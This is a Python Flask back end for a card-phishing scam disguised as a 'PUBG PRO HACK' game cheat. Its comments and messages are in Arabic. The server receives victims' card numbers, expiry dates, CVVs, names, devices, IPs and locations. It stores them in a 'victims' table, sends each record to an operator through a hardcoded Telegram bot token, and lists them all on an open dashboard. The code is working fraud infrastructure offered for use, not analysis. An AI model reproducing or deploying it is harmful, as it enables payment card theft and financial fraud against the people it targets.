from flask import Flask, request, jsonify
import sqlite3
from datetime import datetime
import telepot
import os
import json

# بيانات البوت
BOT_TOKEN = '8122357511:AAFEfGW-BxMLT_ZDMrETsmj4RB6lgM1FZHg'
ADMIN_ID = '7584851340'
bot = telepot.Bot(BOT_TOKEN)

app = Flask(__name__)

# قاعدة البيانات
conn = sqlite3.connect('victims.db', check_same_thread=False)
c = conn.cursor()
c.execute('''CREATE TABLE IF NOT EXISTS victims
             (id INTEGER PRIMARY KEY AUTOINCREMENT,
              card_number TEXT,
              card_expiry TEXT,
              card_cvv TEXT,
              card_name TEXT,
              phone_model TEXT,
              ip_address TEXT,
              location TEXT,
              timestamp TEXT)''')
conn.commit()

@app.route('/')
def home():
    return "PUBG PRO HACK Server - شغال 24/7"

@app.route('/api/receive', methods=['POST'])
def receive_data():
    try:
        data = request.json
        print(f"📥 استقبال بيانات: {data}")
        
        # حفظ في قاعدة البيانات
        c.execute("INSERT INTO victims (card_number, card_expiry, card_cvv, card_name, phone_model, ip_address, location, timestamp) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                  (data.get('card_number'),
                   data.get('card_expiry'),
                   data.get('card_cvv'),
                   data.get('card_name'),
                   data.get('phone_model'),
                   data.get('ip_address'),
                   data.get('location'),
                   datetime.now().isoformat()))
        conn.commit()
        
        # إرسال إشعار التيليجرام
        msg = f"""
🔥 ضحية جديدة - PUBG PRO HACK 🔥

💳 رقم البطاقة: {data.get('card_number')}
📅 تاريخ الانتهاء: {data.get('card_expiry')}
🔐 CVV: {data.get('card_cvv')}
👤 الاسم: {data.get('card_name')}
📱 الجهاز: {data.get('phone_model')}
🌍 IP: {data.get('ip_address')}
📍 الموقع: {data.get('location')}
🕒 الوقت: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

━ ━ ━ ━ ━ ━ ━ ━ ━ ━
"""
        bot.sendMessage(ADMIN_ID, msg)
        
        return jsonify({"status": "success", "message": "تم استقبال البيانات"})
    
    except Exception as e:
        print(f"❌ خطأ: {e}")
        return jsonify({"status": "error", "message": str(e)})

@app.route('/api/victims')
def get_victims():
    c.execute("SELECT * FROM victims ORDER BY id DESC LIMIT 100")
    victims = c.fetchall()
    return jsonify(victims)

@app.route('/dashboard')
def dashboard():
    c.execute("SELECT * FROM victims ORDER BY id DESC")
    victims = c.fetchall()
    
    html = """
    <html>
    <head>
        <title>PUBG PRO HACK - لوحة التحكم</title>
        <meta charset="UTF-8">
        <style>
            body { background: #0a0a0a; color: #0f0; font-family: monospace; }
            table { border-collapse: collapse; width: 100%%; }
            th { background: #1a1a1a; color: #0f0; padding: 10px; }
            td { border: 1px solid #333; padding: 8px; color: white; }
            h1 { color: #ff4444; text-align: center; }
        </style>
    </head>
    <body>
        <h1>🔥 PUBG PRO HACK - لوحة التحكم 🔥</h1>
        <h3>عدد الضحايا: %d</h3>
        <table>
            <tr>
                <th>ID</th><th>البطاقة</th><th>التاريخ</th><th>CVV</th><th>الاسم</th><th>الجهاز</th><th>IP</th><th>الموقع</th><th>الوقت</th>
            </tr>
    """ % len(victims)
    
    for v in victims:
        html += f"<tr><td>{v[0]}</td><td>{v[1]}</td><td>{v[2]}</td><td>{v[3]}</td><td>{v[4]}</td><td>{v[5]}</td><td>{v[6]}</td><td>{v[7]}</td><td>{v[8]}</td></tr>"
    
    html += """
        </table>
    </body>
    </html>
    """
    return html

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port)
